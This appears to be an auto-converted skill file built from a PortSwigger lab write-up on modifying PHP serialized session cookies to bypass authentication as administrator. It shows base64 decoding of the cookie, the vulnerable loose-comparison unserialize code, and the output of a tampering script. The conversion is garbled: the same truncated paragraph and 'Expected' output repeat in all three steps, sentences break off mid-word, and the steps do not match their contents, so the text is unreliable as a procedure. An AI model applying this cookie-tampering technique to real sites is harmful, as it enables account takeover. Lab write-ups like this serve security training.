---
id: challenge-modifying-serialized-data-types-8a3f81
name: Modifying serialized data types
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Modifying serialized data types! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [modifying serialized data types, authentication_bypass, unknown, modifying, serialized, data, types]
tools: [burpsuite]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-b05ce20d91b5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Modifying serialized data types

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-b05ce20d91b5.json` (`TECH-928AE155FFC987C1`)
**Source validation:** `imported`

## When to use

- Modifying serialized data types
- authentication_bypass
- Unknown

## Steps

### 1. Exploitation

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is a padding in base64. Let's base64 decode that: It's a PHP deserialized object! Let's break it down: O:4:"User" means there is an User object, and it's length is 4 characters long 2 means there are 2 attributes: s:8:"username" means the first attribute is called username, and it's length is 8 characters l Documented artifact: Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJpYzRnanAybGN4bnd2dmlrYjhhOWUwMm0wYjd4NXhiayI7fQ==

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# hash-identifier 'ic4gjp2lcxnwvvikb8a9e02m0b7x5xbk' [...] Possible Hashs: [+] MD5 [+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username))) [...] ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# php serialization.php [+] Deserialized: object(__PHP_Incomplete_Class)#1 (3) { ["__PHP_Incomplete_Class_Name"]=> string(4) "User" ["username"]=> string(13) "administrator" ["access_token"]=> in

### 2. Exploitation (command 2)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is a padding in base64. Let's base64 decode that: It's a PHP deserialized object! Let's break it down: O:4:"User" means there is an User object, and it's length is 4 characters long 2 means there are 2 attributes: s:8:"username" means the first attribute is called username, and it's length is 8 characters l Documented artifact: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# echo -n 'Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJpYzRnanAybGN4bnd2dmlrYjhhOWUwMm0wYjd4NXhiayI7fQ==' | base64 -d O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"ic4gjp2lcxnwvvikb8a9e02m0b7x5xbk";}

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# hash-identifier 'ic4gjp2lcxnwvvikb8a9e02m0b7x5xbk' [...] Possible Hashs: [+] MD5 [+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username))) [...] ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# php serialization.php [+] Deserialized: object(__PHP_Incomplete_Class)#1 (3) { ["__PHP_Incomplete_Class_Name"]=> string(4) "User" ["username"]=> string(13) "administrator" ["access_token"]=> in

### 3. Exploitation (command 3)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is a padding in base64. Let's base64 decode that: It's a PHP deserialized object! Let's break it down: O:4:"User" means there is an User object, and it's length is 4 characters long 2 means there are 2 attributes: s:8:"username" means the first attribute is called username, and it's length is 8 characters l

```bash
$User = unserialize($_COOKIE);

if ($User['access_token'] == $password){
    // Login successful
};
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# hash-identifier 'ic4gjp2lcxnwvvikb8a9e02m0b7x5xbk' [...] Possible Hashs: [+] MD5 [+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username))) [...] ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization] └─# php serialization.php [+] Deserialized: object(__PHP_Incomplete_Class)#1 (3) { ["__PHP_Incomplete_Class_Name"]=> string(4) "User" ["username"]=> string(13) "administrator" ["access_token"]=> in

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
